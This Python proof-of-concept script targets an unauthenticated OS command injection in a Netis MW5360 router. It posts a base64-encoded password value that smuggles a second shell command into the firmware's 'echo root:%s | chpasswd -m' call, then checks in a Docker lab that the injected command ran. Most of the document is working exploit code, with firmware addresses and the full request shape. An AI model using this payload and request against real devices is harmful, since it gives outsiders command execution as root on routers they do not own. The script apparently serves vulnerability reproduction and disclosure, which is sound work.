#!/usr/bin/env python3
"""VULN-mw5360-35 - Netis Systems MW5360 V1.0.1.7563 unauthenticated OS command
injection via the MIB field password (admin password), executed by cscripts
password.sh (CWE-78).

Vendor /bin/script/*.sh are all symlinks to the vendor ELF /bin/script/cscripts
(MIPS32-LE, uClibc, 173 KB).  Invoked with argv[0] ending in password.sh it
runs call_password (0x40b4d0):

    apmib_get(0x15d, username)       ; 0x40b544  (username)
    apmib_get(0x15e, password)       ; 0x40b550  (password, 64-byte string)
    ...
    RunSystemCmd("echo root:%s | chpasswd -m", password);   ; 0x40b5c4, line 0x22

The %s is NOT quoted: a `;` in the password ends the echo command and the
rest runs in /bin/sh.

The trigger is the same unauthenticated POST that sets the password:
skk_set.cgi -> loop_set stores the form field `password` (base64-decoded,
oid 0x15e) -> the setter table entry `passwd_set` (index 52, 0x43b2a0) has
h2 == NULL and w3 == the COPY-relocated /bin/script/password.sh string, so
the dispatcher (netis.cgi 0x4196e4..0x419734) calls shell_exec({w3, NULL})
right after the write succeeds (same entry as VULN-mw5360-11's authz bug).

LAB NOTE: inside this Docker lab the vendor ELF /bin/script/password.sh
cannot be executed by /bin/sh (its e_ident[8] is 1 while the qemu-mipsel
binfmt magic requires 0), so the shell_exec call made by the dispatcher fails
with exec-format errors.  The PoC therefore invokes the very same vendor
script directly under /qemu-mipsel-static:

    docker exec <container> /hostbin/busybox timeout 15 \
        /qemu-mipsel-static /bin/script/password.sh

which is the same script the dispatcher's shell_exec("/bin/script/password.sh")
runs.

Checks (all must hold for PASS):
  1. baseline: the marker file does not already contain this run's nonce;
  2. no session: skk_get routerState login_flag=0;
  3. control: benign password -> ["SUCCESS"], password.sh -> no nonce in /tmp/r35;
  4. control: payload stored as password but password.sh not run -> no nonce;
  5. trigger: password = x;echo${IFS}<nonce>>/tmp/r35;# stored via skk_set,
     then password.sh runs -> /tmp/r35 contains exactly the nonce.

Usage:
    python3 poc/vuln-mw5360-35-cmdinj-password-chpasswd.py --target http://127.0.0.1:56538
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-35-cmdinj-password-chpasswd.py --target 127.0.0.1 --port 56538
"""
import argparse
import base64
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SET_PATH = "/cgi-bin/skk_set.cgi"
MARKER = "/tmp/r35"
SCRIPT = "/bin/script/password.sh"
QEMU = "/qemu-mipsel-static"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def payload_for(n):
    """password payload: break out of `echo root:%s | chpasswd -m`."""
    return "x;echo${IFS}" + n + ">" + MARKER + ";#"


def b64(s):
    return base64.b64encode(s.encode("utf-8")).decode("ascii")


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "request failed: %s" % e


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, "docker ps failed: %s" % e
    for line in r.stdout.splitlines():
        if ":%d->" % port in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh, timeout=30):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=timeout)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def run_password_sh(container):
    """Lab workaround: run the vendor script under qemu-mipsel-static."""
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "timeout", "15",
                            QEMU, SCRIPT], capture_output=True, timeout=45)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def post_password(base, newpw):
    """The VULN-11 request shape: passwd_set=passwd_set + b64 password pair."""
    pw = b64(newpw)
    body = urllib.parse.urlencode({
        "mode_name": "skk_set", "app": "passwd", "passwd_set": "passwd_set",
        "password": pw, "new_pwd_confirm": pw, "wl_link": "0",
    }).encode()
    return http_request(base + SET_PATH, method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=body)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def read_marker(container):
    rc, out = dexe(container, "cat %s 2>/dev/null || true" % MARKER)
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = "http://%s:%d" % (host, port)
    n = nonce()
    print("target=%s nonce=%s" % (base, n or "-"))

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print("[FAIL] find container for port %d: %s" % (port, why))
            finish("UNVERIFIED", "cannot locate lab container publishing port %d: %s" % (port, why))
    print("container=%s" % container)

    checks = Checks()

    # 1) baseline: marker must not already hold this run's nonce
    out = read_marker(container)
    checks.add("baseline: marker does not contain this run's nonce",
               not (n and n in out), "marker=%s content=%r" % (MARKER, out.strip()[:60]))

    # 2) unauthenticated
    st, body = http_request(base + STATE_QUERY)
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated: routerState login_flag=0 (no Cookie sent)",
               st == 200 and lf == "0", "HTTP %d login_flag=%s" % (st, lf))

    # 3) control: benign password
    st, body = post_password(base, "ControlPass12345")
    rc, sout = run_password_sh(container)
    out = read_marker(container)
    checks.add("control: benign password -> SUCCESS, password.sh writes no nonce",
               st == 200 and "SUCCESS" in body and not (n and n in out),
               "HTTP %d body=%r marker=%r" % (st, body.strip()[:40], out.strip()[:40]))

    # 4) control: payload stored as the password, but password.sh not run yet
    pl = payload_for(n)
    if len(pl) >= 64:
        print("[FAIL] payload too long for the 64-byte password field: %d" % len(pl))
        finish("FAIL", "payload too long: %d >= 64" % len(pl))
    st, body = post_password(base, pl)
    out = read_marker(container)
    checks.add("control: payload stored in MIB but password.sh not run -> no nonce",
               st == 200 and "SUCCESS" in body and not (n and n in out),
               "HTTP %d body=%r marker=%r" % (st, body.strip()[:40], out.strip()[:40]))

    # 5) trigger: run password.sh -> echo root:%s | chpasswd -m -> injected echo
    rc, sout = run_password_sh(container)
    out = read_marker(container)
    print("password.sh output tail: %r" % sout[-200:])
    checks.add("trigger: password.sh ran the injected command - marker contains the nonce",
               bool(n) and n in out, "marker=%s content=%r" % (MARKER, out.strip()[:80]))

    if args.json:
        import json
        print(json.dumps({"checks": checks.items, "container": container}, ensure_ascii=False, indent=2))

    ev = ("unauth POST %s passwd_set=passwd_set password=b64(payload) stored the admin password "
          "(oid 0x15e); cscripts password.sh call_password 0x40b4d0 built 'echo root:%%s | chpasswd -m' "
          "from it and ran it: marker %s contains the nonce; benign and no-trigger controls wrote no nonce; "
          "login_flag=0" % (SET_PATH, MARKER))
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
